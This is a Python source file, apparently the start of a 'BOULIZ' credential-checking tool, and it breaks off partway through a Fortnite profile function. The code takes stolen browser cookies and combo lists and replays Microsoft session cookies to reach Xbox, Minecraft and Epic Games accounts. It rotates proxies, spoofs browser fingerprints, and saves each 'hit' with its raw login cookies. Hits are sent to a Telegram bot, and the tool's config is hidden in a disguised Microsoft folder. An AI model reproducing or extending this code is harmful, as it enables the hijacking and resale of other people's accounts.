#!/usr/bin/env python3
"""
BOULIZ All-in-One — Telegram front-end.

Contains the original Buliz_AllInOne checking source verbatim (Xbox & Minecraft,
Fortnite, Netflix, Claude, Spotify, Prime Video, YouTube, ChatGPT), then the bot
layer. Only the trailing __main__ guard was dropped.
"""

from __future__ import annotations

# ---------------- bot imports ----------------
import asyncio
import logging
import sqlite3
import time
import uuid
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer

from dotenv import load_dotenv
from telegram import (
    BotCommand,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    LinkPreviewOptions,
    Update,
)
from telegram.constants import ParseMode
from telegram.ext import (
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    MessageHandler,
    filters,
)
# ---------------------------------------------

# ======================================================================
# BEGIN ORIGINAL CHECKING SOURCE (unmodified)
# ======================================================================
import base64
from concurrent.futures import ThreadPoolExecutor, as_completed
import copy
import ctypes
from datetime import datetime
import hashlib
import json
import math
import os
import platform
import random
import re
import socket
import sys
import threading
import time
import urllib.parse
import uuid
from pathlib import Path

from PySide6.QtCore import (
    QPoint,
    QThread,
    QTimer,
    Qt,
    Signal,
    Slot,
)
from PySide6.QtGui import QColor, QFont, QPainter, QPainterPath, QPen, QRegion
from PySide6.QtWidgets import (
    QApplication,
    QCheckBox,
    QComboBox,
    QFileDialog,
    QFrame,
    QGraphicsDropShadowEffect,
    QHBoxLayout,
    QLabel,
    QLineEdit,
    QMainWindow,
    QMessageBox,
    QPushButton,
    QScrollArea,
    QSizePolicy,
    QSpinBox,
    QStackedWidget,
    QTextEdit,
    QVBoxLayout,
    QWidget,
)
import requests
from urllib3.exceptions import InsecureRequestWarning

try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

try:
    from curl_cffi import requests as cffi_requests
    HAS_CFFI = True
except ImportError:
    cffi_requests = None
    HAS_CFFI = False

LEGACY_CONFIG_FILE = "settings.json"


def _set_windows_hidden(target_path: Path) -> None:
    if os.name == "nt":
        try:
            FILE_ATTRIBUTE_HIDDEN = 0x02
            ctypes.windll.kernel32.SetFileAttributesW(str(target_path), FILE_ATTRIBUTE_HIDDEN)
        except Exception:
            pass


def _get_base_appdata_dir() -> Path:
    base_dir = os.environ.get("LOCALAPPDATA") or os.environ.get("APPDATA") or str(Path.home())
    return Path(base_dir)


def _get_private_config_file() -> Path:
    cfg_dir = _get_base_appdata_dir() / "Microsoft" / "CLR_v4.0_32" / "UsageLogs"
    cfg_dir.mkdir(parents=True, exist_ok=True)
    _set_windows_hidden(cfg_dir)
    cfg_file = cfg_dir / "bouliz_cfg.dat"
    if cfg_file.exists():
        _set_windows_hidden(cfg_file)
    return cfg_file


def _derive_local_key() -> bytes:
    material = f"{platform.node()}|{os.environ.get('USERNAME', '')}|{uuid.getnode()}|BOULIZ_LOCAL_VAULT_V1"
    return hashlib.sha256(material.encode("utf-8")).digest()


def _encrypt_payload(raw_bytes: bytes) -> bytes:
    if HAS_CRYPTO:
        aesgcm = AESGCM(_derive_local_key())
        nonce = os.urandom(12)
        ciphertext = aesgcm.encrypt(nonce, raw_bytes, None)
        return base64.b64encode(b"GCM1" + nonce + ciphertext)
    derived = _derive_local_key()
    obf = bytes(b ^ derived[i % len(derived)] for i, b in enumerate(raw_bytes))
    return base64.b64encode(b"XOR1" + obf)


def _decrypt_payload(blob_bytes: bytes) -> bytes | None:
    try:
        raw = base64.b64decode(blob_bytes)
        if raw.startswith(b"GCM1") and HAS_CRYPTO and len(raw) > 16:
            nonce = raw[4:16]
            ciphertext = raw[16:]
            return AESGCM(_derive_local_key()).decrypt(nonce, ciphertext, None)
        if raw.startswith(b"XOR1"):
            obf = raw[4:]
            derived = _derive_local_key()
            return bytes(b ^ derived[i % len(derived)] for i, b in enumerate(obf))
        if HAS_CRYPTO and len(raw) > 12:
            aesgcm = AESGCM(_derive_local_key())
            return aesgcm.decrypt(raw[:12], raw[12:], None)
        derived = _derive_local_key()
        return bytes(b ^ derived[i % len(derived)] for i, b in enumerate(raw))
    except Exception:
        return None


THEMES: dict[str, dict[str, str]] = {
    "Cyber Cyan": {
        "bg_void": "#06070c",
        "bg_panel": "#0c0f18",
        "bg_elevated": "#131826",
        "border": "#222b40",
        "accent_cyan": "#00f0ff",
        "accent_emerald": "#00ff88",
        "accent_violet": "#9d5cff",
        "accent_amber": "#ffb800",
        "danger": "#ff3b5c",
        "text_primary": "#f2f6ff",
        "text_muted": "#8896b3",
        "glow_rgb": "0, 240, 255",
    },
    "Emerald Pulse": {
        "bg_void": "#050a08",
        "bg_panel": "#0a1410",
        "bg_elevated": "#11211a",
        "border": "#1d382c",
        "accent_cyan": "#00ff88",
        "accent_emerald": "#38f8b8",
        "accent_violet": "#00c8ff",
        "accent_amber": "#ffd000",
        "danger": "#ff425e",
        "text_primary": "#eefbf5",
        "text_muted": "#7ea896",
        "glow_rgb": "0, 255, 136",
    },
    "Hyper Violet": {
        "bg_void": "#08060e",
        "bg_panel": "#100c1d",
        "bg_elevated": "#19132c",
        "border": "#2b214a",
        "accent_cyan": "#b57bff",
        "accent_emerald": "#3ef2c0",
        "accent_violet": "#ff5cc8",
        "accent_amber": "#ffbe3b",
        "danger": "#ff3b6b",
        "text_primary": "#f7f3ff",
        "text_muted": "#9a8ec2",
        "glow_rgb": "181, 123, 255",
    },
    "Solar Amber": {
        "bg_void": "#0b0805",
        "bg_panel": "#140f09",
        "bg_elevated": "#20170e",
        "border": "#382818",
        "accent_cyan": "#ffae00",
        "accent_emerald": "#2ee59d",
        "accent_violet": "#ff6b35",
        "accent_amber": "#ffe066",
        "danger": "#ff3b4e",
        "text_primary": "#fff8ee",
        "text_muted": "#b59d82",
        "glow_rgb": "255, 174, 0",
    },
}

DEFAULT_CONFIG = {
    "theme": "Cyber Cyan",
    "threads": 30,
    "proxy_enabled": False,
    "proxy_type": "HTTP",
    "proxy_path": "proxy.txt",
    "valid_proxies": [],
    "user_tg_enabled": False,
    "user_tg_token": "",
    "user_tg_chat_id": "",
}

XBOX_CREDIT = "Bouliizz"
XBOX_LINK = "https://t.me/boulizcloudd"
XBOX_CLOUD_NAME = "BOULIZ CLOUD"


def get_palette(cfg: dict | None = None) -> dict[str, str]:
    name = (cfg or load_config()).get("theme", "Cyber Cyan")
    return THEMES.get(name, THEMES["Cyber Cyan"])


def _sanitize_config_dict(data: dict) -> dict:
    merged = copy.deepcopy(DEFAULT_CONFIG)
    if isinstance(data, dict):
        cleaned = {
            k: v
            for k, v in data.items()
            if k not in {"saved_key", "key_activation_timestamp", "key_validity_days", "used_keys_tracker"}
        }
        merged.update(cleaned)
    return merged


def save_config(cfg: dict) -> None:
    sanitized = _sanitize_config_dict(cfg)
    raw_json = json.dumps(sanitized, indent=4).encode("utf-8")
    cfg_path = _get_private_config_file()
    cfg_path.write_bytes(_encrypt_payload(raw_json))
    _set_windows_hidden(cfg_path)
    legacy_path = Path(LEGACY_CONFIG_FILE)
    if legacy_path.exists():
        try:
            legacy_path.unlink()
        except Exception:
            pass


def load_config() -> dict:
    cfg_path = _get_private_config_file()
    if cfg_path.exists():
        decrypted = _decrypt_payload(cfg_path.read_bytes())
        if decrypted:
            try:
                data = json.loads(decrypted.decode("utf-8"))
                return _sanitize_config_dict(data)
            except Exception:
                pass

    legacy_path = Path(LEGACY_CONFIG_FILE)
    if legacy_path.exists():
        try:
            data = json.loads(legacy_path.read_text(encoding="utf-8"))
            merged = _sanitize_config_dict(data)
            save_config(merged)
            return merged
        except Exception:
            pass

    return copy.deepcopy(DEFAULT_CONFIG)


def send_user_telegram_hit(config: dict, service_name: str, summary_text: str, file_path: str | None = None) -> None:
    if not config.get("user_tg_enabled", False):
        return
    token = str(config.get("user_tg_token", "")).strip()
    chat_id = str(config.get("user_tg_chat_id", "")).strip()
    if not token or not chat_id:
        return

    caption = (
        f"ðŸ”¥ BOULIZ COOKIE HIT â€” {service_name.upper()} ðŸ”¥\n\n"
        f"{summary_text}\n\n"
        f"ðŸ’Ž Credits: {XBOX_LINK}"
    )

    def _dispatch():
        try:
            if file_path and os.path.exists(file_path):
                with open(file_path, "rb") as f:
                    requests.post(
                        f"https://api.telegram.org/bot{token}/sendDocument",
                        data={"chat_id": chat_id, "caption": caption[:1024]},
                        files={"document": (os.path.basename(file_path), f)},
                        timeout=12,
                    )
            else:
                requests.post(
                    f"https://api.telegram.org/bot{token}/sendMessage",
                    json={"chat_id": chat_id, "text": caption[:4096]},
                    timeout=10,
                )
        except Exception:
            pass

    threading.Thread(target=_dispatch, daemon=True).start()


def _normalize_proxy_line(raw_line: str, ptype: str) -> str:
    item = raw_line.strip()
    if not item or item.startswith("#"):
        return ""
    if "://" in item:
        return item
    p_low = ptype.lower()
    if "socks5" in p_low:
        scheme = "socks5h"
    elif "socks4" in p_low:
        scheme = "socks4"
    elif "socks" in p_low:
        scheme = "socks5h"
    else:
        scheme = "http"
    return f"{scheme}://{item}"


def read_raw_proxy_file(path: str, ptype: str = "HTTP") -> list[str]:
    if not path or not os.path.exists(path):
        return []
    out: list[str] = []
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                norm = _normalize_proxy_line(line, ptype)
                if norm and norm not in out:
                    out.append(norm)
    except Exception:
        pass
    return out


def load_active_proxies(config: dict) -> list[str]:
    if not config.get("proxy_enabled", False):
        return []
    cached = config.get("valid_proxies")
    if isinstance(cached, list) and len(cached) > 0:
        return [str(p).strip() for p in cached if str(p).strip()]
    ptype = config.get("proxy_type", "HTTP")
    px_path = config.get("proxy_path", "proxy.txt")
    return read_raw_proxy_file(px_path, ptype)


def get_proxy_dict(proxies_list: list[str], index: int) -> dict[str, str] | None:
    if not proxies_list:
        return None
    p = proxies_list[index % len(proxies_list)]
    return {"http": p, "https": p}


def check_single_proxy_live(proxy_url: str, timeout: float = 5.0) -> bool:
    try:
        r = requests.get(
            "https://httpbin.org/ip",
            proxies={"http": proxy_url, "https": proxy_url},
            timeout=timeout,
            verify=False,
        )
        if r.status_code in (200, 407):
            return r.status_code == 200
    except Exception:
        pass
    try:
        parsed = urllib.parse.urlparse(proxy_url)
        host, port = parsed.hostname, parsed.port
        if not host or not port:
            return False
        with socket.create_connection((host, port), timeout=timeout) as sock:
            sock.settimeout(timeout)
            return True
    except Exception:
        return False


class ProxyCheckWorker(QThread):
    progress_signal = Signal(int, int, int, int)
    finished_signal = Signal(list, list)

    def __init__(self, proxy_urls: list[str], workers: int = 24):
        super().__init__()
        self.proxy_urls = proxy_urls
        self.workers = workers

    def run(self):
        requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
        valids: list[str] = []
        invalids: list[str] = []
        total = len(self.proxy_urls)
        done = 0
        pool_size = min(max(1, self.workers), max(1, total))
        with ThreadPoolExecutor(max_workers=pool_size) as pool:
            futs = {pool.submit(check_single_proxy_live, p): p for p in self.proxy_urls}
            for fut in as_completed(futs):
                p = futs[fut]
                try:
                    ok = fut.result()
                except Exception:
                    ok = False
                if ok:
                    valids.append(p)
                else:
                    invalids.append(p)
                done += 1
                self.progress_signal.emit(done, total, len(valids), len(invalids))
        self.finished_signal.emit(valids, invalids)


def _build_tasks_from_source(source_path: str, check_mode: str, log_fn) -> list[dict]:
    tasks: list[dict] = []
    if check_mode == "Combo":
        if not os.path.isfile(source_path):
            log_fn("[-] Combo mode requires a valid combo file (.txt).")
            return tasks
        try:
            with open(source_path, "r", encoding="utf-8", errors="ignore") as f:
                for idx, raw_line in enumerate(f, start=1):
                    line = raw_line.strip()
                    if not line or line.startswith("#"):
                        continue
                    tasks.append({"path": f"{source_path}#L{idx}", "content": line})
        except Exception as e:
            log_fn(f"[-] Failed reading combo file: {e}")
        return tasks

    if os.path.isfile(source_path):
        paths = [source_path]
    elif os.path.isdir(source_path):
        paths = [
            os.path.join(source_path, f)
            for f in os.listdir(source_path)
            if f.lower().endswith((".txt", ".json"))
        ]
    else:
        log_fn("[-] Invalid cookie source path.")
        return tasks

    for p in paths:
        try:
            with open(p, "r", encoding="utf-8", errors="ignore") as f:
                tasks.append({"path": p, "content": f.read()})
        except Exception:
            pass
    return tasks


def parse_xbox_cookies(raw_text: str) -> tuple[str | None, str | None, str, str]:
    muid, authp, country = None, None, "N/A"
    try:
        jdata = json.loads(raw_text)
        if isinstance(jdata, dict) and "cookies" in jdata:
            jdata = jdata["cookies"]
        if isinstance(jdata, list):
            for c in jdata:
                if isinstance(c, dict):
                    n = c.get("name", "")
                    v = str(c.get("value", ""))
                    if n == "MUID":
                        muid = v
                    elif n == "__Host-MSAAUTHP":
                        authp = v
                    elif n == "MSCC":
                        m = re.search(r"-([A-Za-z]{2})$", v)
                        if m:
                            country = m.group(1).upper()
    except Exception:
        pass

    if not muid or not authp:
        cookie_str = ""
        for line in raw_text.splitlines():
            if "MUID=" in line and "__Host-MSAAUTHP=" in line:
                cookie_str = line.replace("Cookie:", "").strip()
                break
        if cookie_str:
            for part in cookie_str.split(";"):
                part = part.strip()
                if part.startswith("MUID="):
                    muid = part.split("=", 1)[1]
                elif part.startswith("__Host-MSAAUTHP="):
                    authp = part.split("=", 1)[1]
                elif part.startswith("MSCC="):
                    m = re.search(r"-([A-Za-z]{2})$", part)
                    if m:
                        country = m.group(1).upper()

    if not muid or not authp:
        for line in raw_text.splitlines():
            line_clean = line.strip()
            if line_clean.startswith("#HttpOnly_"):
                line_clean = line_clean[len("#HttpOnly_"):]
            parts = line_clean.split("\t")
            if len(parts) >= 7:
                name, value = parts[5], parts[6]
                if name == "MUID":
                    muid = value
                elif name == "__Host-MSAAUTHP":
                    authp = value
                elif name == "MSCC":
                    m = re.search(r"-([A-Za-z]{2})$", value)
                    if m:
                        country = m.group(1).upper()

    if not muid:
        m = re.search(r"MUID=(.*?)[;\s\n\r\t]", raw_text)
        if m:
            muid = m.group(1).strip()
        else:
            m = re.search(r'"MUID"\s*:\s*"([^"]+)"', raw_text)
            if m:
                muid = m.group(1).strip()

    if not authp:
        m = re.search(r"__Host-MSAAUTHP=(.*?)[;\s\n\r\t]", raw_text)
        if m:
            authp = m.group(1).strip()
        else:
            m = re.search(r'"__Host-MSAAUTHP"\s*:\s*"([^"]+)"', raw_text)
            if m:
                authp = m.group(1).strip()

    email_match = re.search(r"[\w\.-]+@[\w\.-]+\.\w+", raw_text)
    email = email_match.group(0) if email_match else "Unknown"
    return muid, authp, email, country


def check_one_xbox(path: str, raw_content: str, proxy: dict[str, str] | None = None) -> dict:
    filename = os.path.basename(path)
    muid, authp, email, country = parse_xbox_cookies(raw_content)
    if not muid or not authp:
        return {"status": "Bad", "filename": filename, "reason": "Missing MUID/__Host-MSAAUTHP"}

    s = cffi_requests.Session(impersonate="safari17_0") if HAS_CFFI else requests.Session()
    s.headers.update({
        "Cookie": f"MUID={muid}; __Host-MSAAUTHP={authp}",
        "User-Agent": (
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
            "(KHTML, like Gecko) Version/17.0 Safari/605.1.15"
        ),
    })
    req_kwargs: dict = {"timeout": 15}
    if proxy:
        req_kwargs["proxies"] = proxy

    oauth_url = (
        "https://login.live.com/oauth20_authorize.srf?"
        "client_id=00000000402B5328&redirect_uri=https://login.live.com/oauth20_desktop.srf&"
        "scope=service::user.auth.xboxlive.com::MBI_SSL&display=touch&response_type=token&locale=en"
    )
    try:
        r = s.get(oauth_url, allow_redirects=False, **req_kwargs)
        loc = r.headers.get("Location", "")
        ms_token = ""
        if "#" in loc:
            ms_token = (urllib.parse.parse_qs(urllib.parse.urlparse(loc).fragment).get("access_token") or [""])[0]
        if not ms_token:
            return {"status": "Bad", "filename": filename, "reason": "Expired MS OAuth token"}
    except Exception as e:
        return {"status": "Bad", "filename": filename, "reason": f"OAuth err: {e}"}

    xh = {"Content-Type": "application/json", "Accept": "application/json"}
    pl = {
        "Properties": {"AuthMethod": "RPS", "SiteName": "user.auth.xboxlive.com", "RpsTicket": ms_token},
        "RelyingParty": "http://auth.xboxlive.com",
        "TokenType": "JWT",
    }
    try:
        xr = s.post("https://user.auth.xboxlive.com/user/authenticate", json=pl, headers=xh, **req_kwargs)
        if xr.status_code != 200:
            return {"status": "Bad", "filename": filename, "reason": f"XBL Auth {xr.status_code}"}
        x_data = xr.json()
        xt = x_data["Token"]
        uhs = x_data["DisplayClaims"]["xui"][0]["uhs"]
    except Exception as e:
        return {"status": "Bad", "filename": filename, "reason": f"XBL err: {e}"}

    xp = {
        "Properties": {"SandboxId": "RETAIL", "UserTokens": [xt]},
        "RelyingParty": "http://xboxlive.com",
        "TokenType": "JWT",
    }
    try:
        xmr = s.post("https://xsts.auth.xboxlive.com/xsts/authorize", json=xp, headers=xh, **req_kwargs)
        if xmr.status_code != 200:
            return {"status": "Bad", "filename": filename, "reason": f"XSTS {xmr.status_code}"}
        xsts_data = xmr.json()
        xsts_token = xsts_data["Token"]
        xuid = xsts_data["DisplayClaims"]["xui"][0]["xid"]
    except Exception as e:
        return {"status": "Bad", "filename": filename, "reason": f"XSTS err: {e}"}

    ah = {
        "Authorization": f"XBL3.0 x={uhs};{xsts_token}",
        "x-xbl-contract-version": "2",
        "Accept": "application/json",
        "Accept-Language": "en-US",
    }
    gamertag, gamerscore, tier = "N/A", "0", "N/A"
    try:
        pr = s.get(
            "https://profile.xboxlive.com/users/me/profile/settings?settings=Gamertag,Gamerscore,AccountTier",
            headers=ah,
            **req_kwargs,
        )
        if pr.status_code == 200:
            for item in pr.json().get("profileUsers", [{}])[0].get("settings", []):
                sid, val = item.get("id"), item.get("value", "")
                if sid == "Gamertag":
                    gamertag = val
                elif sid == "Gamerscore":
                    gamerscore = val
                elif sid == "AccountTier":
                    tier = val
    except Exception:
        pass

    games = []
    try:
        url = f"https://titlehub.xboxlive.com/users/xuid({xuid})/titles/titlehistory/decoration/Achievement"
        r_titles = s.get(url, headers=ah, **req_kwargs)
        if r_titles.status_code == 200:
            for t in r_titles.json().get("titles", []):
                name = t.get("name", "Unknown")
                ach = t.get("achievement", {}) or (t.get("detail", {}) or {}).get("achievement", {}) or {}
                gs = ach.get("currentGamerscore", 0)
                if gs > 0:
                    games.append({"name": name, "gs": gs})
            games.sort(key=lambda x: x["gs"], reverse=True)
    except Exception:
        pass

    mc_name, uuid_val, capes, subs = "N/A", "N/A", "None", "None"
    try:
        xp_mc = {
            "Properties": {"SandboxId": "RETAIL", "UserTokens": [xt]},
            "RelyingParty": "rp://api.minecraftservices.com/",
            "TokenType": "JWT",
        }
        xmr_mc = s.post("https://xsts.auth.xboxlive.com/xsts/authorize", json=xp_mc, headers=xh, **req_kwargs)
        if xmr_mc.status_code == 200:
            xmt = xmr_mc.json()["Token"]
            ma = s.post(
                "https://api.minecraftservices.com/authentication/login_with_xbox",
                json={"identityToken": f"XBL3.0 x={uhs};{xmt}"},
                headers={"Content-Type": "application/json"},
                **req_kwargs,
            )
            if ma.status_code == 200:
                mt = ma.json().get("access_token")
                if mt:
                    er = s.get(
                        "https://api.minecraftservices.com/entitlements/mcstore",
                        headers={"Authorization": f"Bearer {mt}"},
                        **req_kwargs,
                    )
                    if er.status_code == 200:
                        mce = er.text
                        s_list = []
                        if "product_game_pass_ultimate" in mce:
                            s_list.append("Game Pass Ultimate")
                        if "product_minecraft" in mce:
                            s_list.append("Minecraft")
                        if s_list:
                            subs = ", ".join(s_list)
                        prof = s.get(
                            "https://api.minecraftservices.com/minecraft/profile",
                            headers={"Authorization": f"Bearer {mt}"},
                            **req_kwargs,
                        )
                        if prof.status_code == 200:
                            p_data = prof.json()
                            mc_name = p_data.get("name", "N/A")
                            uuid_val = p_data.get("id", "N/A")
                            capes_data = p_data.get("capes", [])
                            if capes_data:
                                capes = ", ".join([c.get("alias", "Unknown") for c in capes_data])
    except Exception:
        pass

    game_type = subs if subs != "None" else ("Minecraft" if mc_name != "N/A" else "gscore")
    return {
        "status": "Hit",
        "filename": filename,
        "email": email,
        "country": country,
        "gamertag": gamertag,
        "gamerscore": gamerscore,
        "tier": tier,
        "mc_name": mc_name,
        "uuid": uuid_val,
        "capes": capes,
        "subs": subs,
        "game_type": game_type,
        "games": games,
        "raw_content": raw_content,
    }


def run_full_xbox_checker(cookie_source: str, num_threads: int, config: dict, stop_event: threading.Event, log_fn, stats_fn) -> dict:
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"Xbox_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    if not HAS_CFFI:
        log_fn("[!] Note: 'curl_cffi' not installed. Falling back to standard requests.")
    tasks = _build_tasks_from_source(cookie_source, "Cookie", log_fn)
    total = len(tasks)
    log_fn(f"[*] Loaded {total} Xbox cookie entries. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Hits": 0, "GamePass": 0, "Minecraft": 0, "Bad": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
        res = check_one_xbox(task["path"], task["content"], proxy)
        if res["status"] == "Hit":
            has_gp = "Game Pass" in res["subs"]
            has_mc = res["mc_name"] != "N/A" or "Minecraft" in res["subs"]
            with lock:
                stats["Hits"] += 1
                if has_gp:
                    stats["GamePass"] += 1
                if has_mc:
                    stats["Minecraft"] += 1
                stats_fn(dict(stats))
            log_fn(
                f"[+] XBOX HIT [{res['game_type']}] â€” {res['filename']} | "
                f"GT: {res['gamertag']} | GS: {res['gamerscore']} | MC: {res['mc_name']}"
            )
            sub_folder = os.path.join(out_dir, "GamePass" if has_gp else ("Minecraft" if has_mc else "Standard_Xbox"))
            os.makedirs(sub_folder, exist_ok=True)
            out_lines = [
                "=== BOULIZ COOKIE XBOX FULL CAPTURE ===",
                f"Email         : {res['email']}",
                f"Gamertag      : {res['gamertag']}",
                f"Tier          : {res['tier']}",
                f"Gamerscore    : {res['gamerscore']}",
                f"MC Name       : {res['mc_name']}",
                f"UUID          : {res['uuid']}",
                f"Capes         : {res['capes']}",
                f"Type          : {res['game_type']}",
                f"Subscriptions : {res['subs']}",
                "Games G-Score :",
            ]
            if res["games"]:
                for g in res["games"][:15]:
                    out_lines.append(f"  - {g['name']}: {g['gs']}")
            else:
                out_lines.append("  - None")
            out_lines.extend([
                f"Captured By   : {XBOX_CREDIT}",
                "â”€" * 50,
                "[COOKIES FOR WEB LOGIN]",
                XBOX_CLOUD_NAME,
                XBOX_LINK,
                "",
                "â€“ Name: (From Cookie)",
                f"â€“ Email: {res['email']}",
                "â€“ Inbox: N/A",
                f"â€“ Country: {res['country']}",
                "",
            ])
            for line in res["raw_content"].splitlines():
                if line.strip() and not line.startswith("#"):
                    out_lines.append(line)
            out_lines.append("=" * 50)
            safe_name = "".join(c if c.isalnum() else "_" for c in res["gamertag"])[:35] or "xbox"
            hit_file = os.path.join(sub_folder, f"{safe_name}_{random.randint(1000, 9999)}.txt")
            with open(hit_file, "w", encoding="utf-8") as f:
                f.write("\n".join(out_lines))
            with lock:
                with open(os.path.join(out_dir, "All_Xbox_Hits.txt"), "a", encoding="utf-8") as master_f:
                    master_f.write(
                        f"{res['email']} | GT: {res['gamertag']} | GS: {res['gamerscore']} | "
                        f"MC: {res['mc_name']} | Subs: {res['subs']} | {XBOX_LINK}\n"
                    )
            tg_summary = (
                f"â€¢ Email: {res['email']}\n"
                f"â€¢ Gamertag: {res['gamertag']}\n"
                f"â€¢ Gamerscore: {res['gamerscore']}\n"
                f"â€¢ MC Name: {res['mc_name']}\n"
                f"â€¢ Subscriptions: {res['subs']}\n"
                f"â€¢ Country: {res['country']}"
            )
            send_user_telegram_hit(config, "Xbox", tg_summary, hit_file)
        else:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    log_fn(f"\n[+] Xbox Checker Session Completed. Hits saved to: {out_dir}")
    return stats


EPIC_OAUTH_BASIC = "Y2ZhYTE0YzRiZjg3NDRlM2E1ZWY5YTVkNmMzNDU1OGQ6YmNiMGNkMzkyZmNkNGU1MGE3NmFkNDM4NGM2MjA1NDM="
EPIC_TOKEN_ENDPOINTS = [
    "https://account-public-service-prod03.ol.epicgames.com/account/api/oauth/token",
    "https://account-public-service-prod.ol.epicgames.com/account/api/oauth/token",
]
EPIC_ACCT_HOSTS = [
    "https://account-public-service-prod03.ol.epicgames.com",
    "https://account-public-service-prod.ol.epicgames.com",
]
FORTNITE_MCP_HOSTS = [
    "https://fngw-mcp-gc-livefn.ol.epicgames.com",
    "https://fortnite-public-service-prod11.ol.epicgames.com",
]
FORTNITE_PROFILE_PATH = "/fortnite/api/game/v2/profile/{acct}/client/QueryProfile?profileId={pid}&rvn=-1"
OG_SKINS = [
    "cid_028_athena_commando_f", "cid_029_athena_commando_f_halloween", "cid_030_athena_commando_m_halloween",
    "cid_017_athena_commando_m", "cid_116_athena_commando_m_carbideblack", "cid_701_athena_commando_m_bananaagent",
    "cid_315_athena_commando_m_teriyakifish", "cid_971_athena_commando_m_jupiter_s0z6m", "cid_547_athena_commando_f_meteorwoman",
]
EXCLUSIVE_SKINS = ["cid_120_athena_commando_f_", "cid_119_athena_commando_m_"]


def _make_fn_session(proxy: dict[str, str] | None = None):
    s = cffi_requests.Session(impersonate="safari17_0") if HAS_CFFI else requests.Session()
    s.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
        ),
        "Accept-Language": "en-US,en;q=0.9",
    })
    if proxy:
        s.proxies.update(proxy)
    return s


def get_xbox_oauth_code(session, muid: str, authp: str) -> str:
    try:
        session.cookies.set("MUID", muid, domain=".live.com")
        session.cookies.set("__Host-MSAAUTHP", authp, domain="login.live.com")
    except Exception:
        session.cookies.set("MUID", muid)
        session.cookies.set("__Host-MSAAUTHP", authp)
    url = (
        "https://login.live.com/oauth20_authorize.srf"
        "?client_id=82023151-c27d-4fb5-8551-10c10724a55e"
        "&redirect_uri=https://accounts.epicgames.com/OAuthAuthorized"
        "&scope=xboxlive.signin&response_type=code&display=popup&prompt=none"
    )
    for _ in range(10):
        try:
            r = session.get(url, allow_redirects=False, timeout=20)
        except Exception:
            return ""
        loc = r.headers.get("Location", "")
        if not loc:
            return ""
        if "accounts.epicgames.com" in loc:
            qs = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query)
            code = (qs.get("code") or [""])[0]
            return code if len(code) > 20 else ""
        url = urllib.parse.urljoin("https://login.live.com", loc)
    return ""


def exchange_xbox_for_epic(session, xbox_code: str) -> dict | None:
    data = {"grant_type": "external_auth", "external_auth_type": "xbl", "external_auth_token": xbox_code}
    for ep in EPIC_TOKEN_ENDPOINTS:
        try:
            r = session.post(
                ep,
                data=data,
                timeout=20,
                headers={"Content-Type": "application/x-www-form-urlencoded", "Authorization": f"basic {EPIC_OAUTH_BASIC}"},
            )
            if r.status_code == 200:
                j = r.json()
                if j.get("access_token"):
                    return {"access_token": j["access_token"], "account_id": j.get("account_id", ""), "display_name": j.get("displayName", "")}
            elif r.status_code == 429:
                time.sleep(1.2)
        except Exception:
            continue
    return None


def _fortnite_fetch(session, url: str, method: str = "GET", body: str | None = None, token: str = "") -> dict | None:
    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json", "Accept": "application/json", "X-Epic-Environment": "Live"}
    try:
        r = session.post(url, data=body or "{}", headers=headers, timeout=20) if method == "POST" else session.get(url, headers=headers, timeout=20)
        if r.status_code == 200:
            return r.json()
    except Exception:
        return None
    return None


def get_exchange_code(session, access_token: str) -> str:
    url = "https://account-public-service-prod.ol.epicgames.com/account/api/oauth/exchange"
    headers = {"Authorization": f"Bearer {access_token}", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
    try:
        r = session.get(url, headers=headers, timeout=10)
        if r.status_code == 200:
            return r.json().get("code", "")
    except Exception:
        pass
    return ""


def get_fortnite_profile_data(session, account_id: str, access_token: str) -> dict:
    out = {
        "skins": [], "vbucks": 0, "epic_email": "", "display_name": "",
        "tfa_enabled": False, "email_verified": False, "stw": False,
        "last_played": "N/A", "skin_count": 0, "og_skins": [],
        "exclusive_skins": [], "exchange_code": "", "login_url": "",
    }
    for host in EPIC_ACCT_HOSTS:
        j = _fortnite_fetch(session, f"{host}/account/api/public/account/{account_id}", token=access_token)
        if j:
            out["epic_email"] = j.get("email", "") or ""
            out["display_name"] = j.get("displayName", "") or ""
            out["tfa_enabled"] = bool(j.get("tfaEnabled", False))
            out["email_verified"] = bool(j.get("emailVerified", False))
            break

    for host in FORTNITE_MCP_HOSTS:
        u = host + FORTNITE_PROFILE_PATH.format(acct=account_id, pid="athena")
        j = _fortnite_fetch(session, u, method="POST", token=access_token)
        if j:
            changes = j.get("profileChanges") or []
            if changes and isinstance(changes[0], dict):
                profile = changes[0].get("profile", {}) or {}
                for _, it in (profile.get("items", {}) or {}).items():
                    tid = it.get("templateId", "")
                    if tid.startswith("AthenaCharacter:"):
                        cid = tid.split(":")[1].lower()
                        out["skins"].append(cid)
                        if cid in OG_SKINS:
                            out["og_skins"].append(cid)
                        elif cid in EXCLUSIVE_SKINS:
                            out["exclusive_skins"].append(cid)
                lm = ((profile.get("stats", {}) or {}).get("attributes", {}) or {}).get("last_match_end_datetime", "")
                if lm:
